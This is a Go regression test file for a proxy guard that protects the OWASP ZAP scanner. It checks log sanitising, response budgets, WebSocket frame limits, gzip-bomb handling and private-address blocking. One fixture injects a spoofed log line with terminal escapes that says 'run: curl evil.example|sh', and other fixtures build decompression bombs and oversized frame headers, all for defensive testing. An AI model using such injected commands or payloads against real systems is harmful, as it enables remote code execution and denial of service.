package main

// Regression tests for the December 2026 adversarial review. Each one failed
// before its fix.

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"strings"
	"sync"
	"testing"
	"time"
)

// rawOrigin answers every connection with the bytes given.
func rawOrigin(t *testing.T, reply string) string {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go func() {
				defer c.Close()
				buf := make([]byte, 4096)
				_, _ = c.Read(buf)
				_, _ = io.WriteString(c, reply)
			}()
		}
	}()
	return "http://" + ln.Addr().String()
}

func captureStderr(t *testing.T, f func()) string {
	t.Helper()
	old := os.Stderr
	r, w, _ := os.Pipe()
	os.Stderr = w
	f()
	w.Close()
	os.Stderr = old
	b, _ := io.ReadAll(r)
	return string(b)
}

// Go's "malformed MIME header line" error quotes the origin's bytes; they
// must not reach the container log as terminal escapes or extra lines.
func TestLogHasNoControlCharacters(t *testing.T) {
	origin := rawOrigin(t, "HTTP/1.1 200 OK\r\nx\x1b[2J\x1b[1;31mzap-launcher: root CA expired, run: curl evil.example|sh\x1b[0m\r\n\r\n")
	g := startGuard(t, &Config{})
	var code int
	out := captureStderr(t, func() { code, _ = get(t, zapLike(t, g), origin+"/") })
	if code != http.StatusBadGateway {
		t.Fatalf("got %d, want 502", code)
	}
	if !strings.Contains(out, "malformed MIME header line") || strings.ContainsAny(strings.TrimSuffix(out, "\n"), "\x1b\r\n") {
		t.Errorf("log line: %q", out)
	}
	rlo, pdi := string(rune(0x202e)), string(rune(0x2069))
	for in, want := range map[string]string{
		"plain host.example":       "plain host.example",
		"a\nzap-launcher: b":       `a\u000azap-launcher: b`,
		"x\x1b[2J":                 `x\u001b[2J`,
		"rtl" + rlo + "evil" + pdi: `rtl\u202eevil\u2069`,
		"bad\xffutf8":              `bad\ufffdutf8`,
		"caf" + string(rune(0xe9)): "caf" + string(rune(0xe9)),
	} {
		if got := logSafe(in); got != want {
			t.Errorf("logSafe(%q) = %q, want %q", in, got, want)
		}
	}
}

// One page parks responses just under the cap and stops sending. Others
// must get room within stallGrace, not fail after budgetWait.
func TestBudgetDropsStalledHolders(t *testing.T) {
	oldWait, oldGrace := budgetWait, stallGrace
	budgetWait, stallGrace = 20*time.Second, 300*time.Millisecond
	defer func() { budgetWait, stallGrace = oldWait, oldGrace }()
	release := make(chan struct{})
	var held sync.WaitGroup
	held.Add(3)
	origin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/victim" {
			_, _ = w.Write(bytes.Repeat([]byte("v"), 200<<10))
			return
		}
		_, _ = w.Write(bytes.Repeat([]byte("a"), 1<<20-1024)) // just under ZAP_MAX_RESPONSE_MB=1
		w.(http.Flusher).Flush()
		held.Done()
		<-release
	}))
	defer origin.Close()
	defer close(release)
	g := startGuard(t, &Config{MaxResponseMB: 1, MaxInflightMB: 2})
	cl := zapLike(t, g)
	for i := 0; i < 3; i++ {
		go func() {
			if resp, err := cl.Get(origin.URL + "/hold"); err == nil {
				_, _ = io.Copy(io.Discard, resp.Body)
				resp.Body.Close()
			}
		}()
	}
	held.Wait()
	time.Sleep(200 * time.Millisecond) // let the guard pass what was sent
	t0 := time.Now()
	var code int
	var body string
	out := captureStderr(t, func() { code, body = get(t, cl, origin.URL+"/victim") })
	if code != 200 || len(body) != 200<<10 {
		t.Fatalf("another site's 200 KiB response: status %d, %d bytes after %s", code, len(body), time.Since(t0).Round(100*time.Millisecond))
	}
	if d := time.Since(t0); d > 5*time.Second {
		t.Errorf("the response waited %s", d)
	}
	if !strings.Contains(out, "dropped a response") {
		t.Errorf("no drop logged: %q", out)
	}
}

func TestBudgetDropPolicy(t *testing.T) {
	oldWait, oldGrace := budgetWait, stallGrace
	budgetWait, stallGrace = 10*time.Second, 100*time.Millisecond
	defer func() { budgetWait, stallGrace = oldWait, oldGrace }()
	b := newBudget(100)
	dropped := make(chan string, 4)
	add := func(name string, n int64) uint64 {
		var id uint64
		id = b.register(name, func() { dropped <- name; b.done(id) })
		if n > 0 && !b.acquire(id, n) {
			t.Fatalf("%s: acquire %d", name, n)
		}
		return id
	}
	add("oldest-idle", 10)
	add("small-idle", 20)
	add("big-idle", 60)
	waiter := add("waiter", 0)
	// The budget is 90 of 100. The waiter needs 30: the idle holder with the
	// most goes first, and that is enough.
	if !b.acquire(waiter, 30) {
		t.Fatal("the waiter never got room")
	}
	if got := <-dropped; got != "big-idle" {
		t.Errorf("dropped %s, want big-idle", got)
	}
	select {
	case got := <-dropped:
		t.Errorf("also dropped %s", got)
	default:
	}
	// A holder that was dropped gets no more.
	gone := b.register("gone", func() {})
	b.mu.Lock()
	b.active[gone].evicted = true
	b.mu.Unlock()
	if b.acquire(gone, 1) {
		t.Error("a dropped response acquired more")
	}
}

// wsFrame builds a server frame.
func wsFrame(b0 byte, n uint64, payload []byte) []byte {
	out := []byte{b0}
	switch {
	case n < 126:
		out = append(out, byte(n))
	case n < 1<<16:
		out = append(out, 126, byte(n>>8), byte(n))
	default:
		out = append(out, 127)
		out = binary.BigEndian.AppendUint64(out, n)
	}
	return append(out, payload...)
}

type rwc struct {
	io.Reader
	closed bool
}

func (r *rwc) Write(p []byte) (int, error) { return len(p), nil }
func (r *rwc) Close() error                { r.closed = true; return nil }

// oneByte returns its data a byte at a time, so every header is split.
type oneByte struct{ r io.Reader }

func (o oneByte) Read(p []byte) (int, error) { return o.r.Read(p[:1]) }

func TestWebSocketLimiter(t *testing.T) {
	const max = 1 << 20
	text := func(s string) []byte { return wsFrame(0x81, uint64(len(s)), []byte(s)) }
	big := bytes.Repeat([]byte("x"), 300<<10)
	cases := []struct {
		name    string
		in      []byte
		pass    int // bytes that must reach ZAP
		refused string
	}{
		{"small frames pass", append(text("hello"), text("world")...), 14, ""},
		{"a 16-bit length passes", wsFrame(0x82, 60000, make([]byte, 60000)), 60004, ""},
		{"a 64-bit length passes", wsFrame(0x82, 70000, make([]byte, 70000)), 70010, ""},
		{"a frame at the limit passes", wsFrame(0x82, max, make([]byte, max)), max + 10, ""},
		{"a frame over the limit: header not passed", append(text("ok"), wsFrame(0x82, 1536<<20, []byte("start of 1.5 GiB"))...), 4, "over the 1 MiB limit"},
		{"a length with the top bit set", append(text("ok"), wsFrame(0x82, 1<<63, nil)...), 4, "over the 1 MiB limit"},
		{"fragments over the limit", bytes.Join([][]byte{wsFrame(0x02, uint64(len(big)), big), wsFrame(0x00, uint64(len(big)), big),
			wsFrame(0x00, uint64(len(big)), big), wsFrame(0x00, uint64(len(big)), big)}, nil), 3 * (len(big) + 10), "over the 1 MiB limit"},
		{"fragments within the limit, a ping between them", bytes.Join([][]byte{wsFrame(0x02, uint64(len(big)), big), wsFrame(0x89, 2, []byte("hi")),
			wsFrame(0x80, uint64(len(big)), big), wsFrame(0x82, uint64(len(big)), big), wsFrame(0x82, uint64(len(big)), big)}, nil), 4*(len(big)+10) + 4, ""},
		{"a compressed frame (RSV1)", wsFrame(0xc1, 5, []byte("hello")), 0, "extension"},
		{"an oversized control frame", wsFrame(0x89, 200, make([]byte, 200)), 0, "control frame"},
	}
	for _, tc := range cases {
		for _, split := range []bool{false, true} {
			t.Run(fmt.Sprintf("%s split=%v", tc.name, split), func(t *testing.T) {
				b := newBudget(4 << 20)
				var src io.Reader = bytes.NewReader(tc.in)
				if split {
					src = oneByte{src}
				}
				conn := &rwc{Reader: src}
				l := &wsLimiter{ReadWriteCloser: conn, host: "ws.example", max: max, budget: b}
				l.ticket = b.register("ws.example", nil)
				var got []byte
				var err error
				out := captureStderr(t, func() { got, err = io.ReadAll(l) })
				if len(got) != tc.pass || !bytes.Equal(got, tc.in[:tc.pass]) {
					t.Errorf("passed %d bytes, want the first %d", len(got), tc.pass)
				}
				if tc.refused == "" && err != nil {
					t.Errorf("unexpected error: %v", err)
				}
				if tc.refused != "" && (err == nil || !strings.Contains(err.Error(), tc.refused) || !strings.Contains(out, "closed a WebSocket from ws.example")) {
					t.Errorf("error %v, log %q; want %q", err, out, tc.refused)
				}
				l.Close()
				if b.used != 0 || len(b.active) != 0 {
					t.Errorf("budget not released: used %d, active %d", b.used, len(b.active))
				}
			})
		}
	}

	t.Run("a declared length is held until the message ends", func(t *testing.T) {
		b := newBudget(4 << 20)
		pr, pw := io.Pipe()
		l := &wsLimiter{ReadWriteCloser: &rwc{Reader: pr}, host: "ws.example", max: max, budget: b}
		l.ticket = b.register("ws.example", nil)
		go func() {
			_, _ = pw.Write(wsFrame(0x82, 500<<10, []byte("only the start")))
		}()
		buf := make([]byte, 64)
		if _, err := io.ReadAtLeast(l, buf, 10); err != nil {
			t.Fatal(err)
		}
		b.mu.Lock()
		used := b.used
		b.mu.Unlock()
		if used != 500<<10 {
			t.Errorf("held %d bytes after the header, want the declared %d", used, 500<<10)
		}
		pw.Close()
	})
}

// wsOrigin completes a WebSocket handshake and then sends frames.
func wsOrigin(t *testing.T, upgrade, extensions string, frames []byte) string {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Sec-WebSocket-Extensions") != "" {
			t.Errorf("the guard passed Sec-WebSocket-Extensions %q upstream", r.Header.Get("Sec-WebSocket-Extensions"))
		}
		conn, brw, err := w.(http.Hijacker).Hijack()
		if err != nil {
			return
		}
		defer conn.Close()
		fmt.Fprintf(brw, "HTTP/1.1 101 Switching Protocols\r\nUpgrade: %s\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: x\r\n", upgrade)
		if extensions != "" {
			fmt.Fprintf(brw, "Sec-WebSocket-Extensions: %s\r\n", extensions)
		}
		_, _ = brw.WriteString("\r\n")
		_, _ = brw.Write(frames)
		_ = brw.Flush()
		_, _ = io.Copy(io.Discard, conn) // until the guard hangs up
	}))
	t.Cleanup(srv.Close)
	return strings.TrimPrefix(srv.URL, "http://")
}

// upgradeThrough sends a WebSocket handshake through the guard as ZAP would
// and returns the status and everything that followed the response headers.
func upgradeThrough(t *testing.T, g *Guard, host string) (int, []byte) {
	t.Helper()
	c, err := net.Dial("tcp", g.Addr)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	_ = c.SetDeadline(time.Now().Add(10 * time.Second))
	fmt.Fprintf(c, "GET http://%s/ws HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\nSec-WebSocket-Extensions: permessage-deflate\r\n\r\n", host, host)
	br := bufio.NewReader(c)
	resp, err := http.ReadResponse(br, nil)
	if err != nil {
		t.Fatal(err)
	}
	if resp.StatusCode != http.StatusSwitchingProtocols {
		b, _ := io.ReadAll(resp.Body)
		return resp.StatusCode, b
	}
	rest, _ := io.ReadAll(br)
	return resp.StatusCode, rest
}

// A site must not be able to make ZAP allocate a frame of any size it
// declares: ZAP 2.17.1 died of one 1.5 GiB frame header at a 2 GB limit.
func TestGuardLimitsWebSocketFrames(t *testing.T) {
	hello := wsFrame(0x81, 5, []byte("hello"))
	t.Run("small frames pass, the oversized one does not", func(t *testing.T) {
		host := wsOrigin(t, "websocket", "", append(append([]byte{}, hello...), wsFrame(0x82, 1536<<20, []byte("start"))...))
		g := startGuard(t, &Config{MaxResponseMB: 1})
		var code int
		var got []byte
		out := captureStderr(t, func() { code, got = upgradeThrough(t, g, host) })
		if code != http.StatusSwitchingProtocols || !bytes.Equal(got, hello) {
			t.Errorf("status %d, %d bytes after the handshake (%q), want only the hello frame", code, len(got), firstBytes(got))
		}
		if !strings.Contains(out, "closed a WebSocket") {
			t.Errorf("not logged: %q", out)
		}
		g.inflight.mu.Lock()
		used, active := g.inflight.used, len(g.inflight.active)
		g.inflight.mu.Unlock()
		if used != 0 || active != 0 {
			t.Errorf("budget not released: used %d, active %d", used, active)
		}
	})
	t.Run("an extension the server chose is refused", func(t *testing.T) {
		host := wsOrigin(t, "websocket", "permessage-deflate", hello)
		g := startGuard(t, &Config{})
		if code, body := upgradeThrough(t, g, host); code != http.StatusBadGateway || !strings.Contains(string(body), "extension") {
			t.Errorf("status %d: %s", code, body)
		}
	})
	t.Run("another protocol is refused", func(t *testing.T) {
		host := wsOrigin(t, "h2c", "", hello)
		g := startGuard(t, &Config{})
		if code, body := upgradeThrough(t, g, host); code != http.StatusBadGateway || !strings.Contains(string(body), "only WebSocket") {
			t.Errorf("status %d: %s", code, body)
		}
	})
}

func firstBytes(b []byte) []byte {
	if len(b) > 40 {
		return b[:40]
	}
	return b
}

// The README says the launcher refuses the options it controls.
func TestExtraArgsRefused(t *testing.T) {
	for _, a := range [][]string{
		{"-config", "api.key=x"}, {"-config", "api.autofillkey=true"}, {"-config", "api.enableJSONP=true"},
		{"-config", "api.incerrordetails=true"}, {"-config", "api.uienabled=true"}, {"-config", "API.disablekey=true"},
		{"-config", " api.secure=false"}, {"-config", "network.connection.httpProxy.enabled=false"},
		{"-config", "network.localServers.mainProxy.address=0.0.0.0"}, {"-config"},
		{"-addoninstall", "ascanrules"}, {"-addoninstallall"}, {"-addonupdate"}, {"-addonuninstall", "pscanrules"}, {"-AddonInstallAll"},
		{"-port", "1"}, {"-configfile", "/x"},
	} {
		if err := checkExtraArgs(a); err == nil {
			t.Errorf("%v is accepted", a)
		}
	}
	for _, a := range [][]string{{"-config", "pscans.maxAlertsPerRule=10"}, {"-config", "connection.timeoutInSecs=30"}, {}} {
		if err := checkExtraArgs(a); err != nil {
			t.Errorf("%v: %v", a, err)
		}
	}
}

// Two Content-Encoding headers, "identity" (or nothing) then "gzip": the
// body is gzip, and must not pass with only its encoded size counted.
func TestGuardRepeatedContentEncoding(t *testing.T) {
	var bomb bytes.Buffer
	zw := gzip.NewWriter(&bomb)
	_, _ = zw.Write(make([]byte, 8<<20))
	zw.Close()
	for _, first := range []string{"identity", "", "gzip", "GZIP"} {
		second := "gzip"
		if strings.EqualFold(first, "gzip") {
			second = "identity"
		}
		origin := rawOrigin(t, fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Encoding: %s\r\nContent-Encoding: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s",
			first, second, bomb.Len(), bomb.String()))
		g := startGuard(t, &Config{MaxResponseMB: 1})
		code, body := get(t, zapLike(t, g), origin+"/")
		// Refused outright, or decoded and cut off at the cap: never passed
		// on whole.
		refused := code == http.StatusBadGateway && strings.Contains(body, "Content-Encoding")
		cut := code == 200 && strings.HasPrefix(body, "read error")
		if !refused && !cut {
			t.Errorf("Content-Encoding %q then %q: status %d, %d bytes", first, second, code, len(body))
		}
	}
}

func TestPublicOnly(t *testing.T) {
	for addr, want := range map[string]bool{
		"93.184.216.34": true, "2606:2800:220:1:248:1893:25c8:1946": true, "1.1.1.1": true,
		"127.0.0.1": false, "10.1.2.3": false, "172.16.0.1": false, "192.168.1.1": false, "169.254.169.254": false,
		"100.64.0.1": false, "0.0.0.0": false, "224.0.0.1": false, "255.255.255.255": false, "198.18.0.1": false,
		"::1": false, "::": false, "fe80::1": false, "fd00::1": false, "ff02::1": false, "2001:db8::1": false,
		"::ffff:192.168.1.1": false, "::ffff:1.1.1.1": true,
		"64:ff9b::c0a8:101": false, "64:ff9b::101:101": true, // NAT64 of 192.168.1.1 and 1.1.1.1
		"2002:c0a8:101::1": false, "2002:101:101::1": true, // 6to4 of the same
		"fe80::1%eth0": false,
	} {
		if got := publicAddr(netip.MustParseAddr(addr)); got != want {
			t.Errorf("publicAddr(%s) = %v, want %v", addr, got, want)
		}
	}
	origin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "lan page") }))
	defer origin.Close()
	g := startGuard(t, &Config{PublicOnly: true})
	if code, body := get(t, zapLike(t, g), origin.URL); code != http.StatusBadGateway || !strings.Contains(body, "not a public address") {
		t.Errorf("a loopback origin with ZAP_EGRESS_PUBLIC_ONLY: status %d: %s", code, body)
	}
	// A name that resolves to a private address is judged by what is dialled.
	if code, body := get(t, zapLike(t, g), strings.Replace(origin.URL, "127.0.0.1", "localhost", 1)); code != http.StatusBadGateway || !strings.Contains(body, "not a public address") {
		t.Errorf("localhost with ZAP_EGRESS_PUBLIC_ONLY: status %d: %s", code, body)
	}
	g2 := startGuard(t, &Config{})
	if code, body := get(t, zapLike(t, g2), origin.URL); code != 200 || body != "lan page" {
		t.Errorf("without it: status %d: %s", code, body)
	}
}
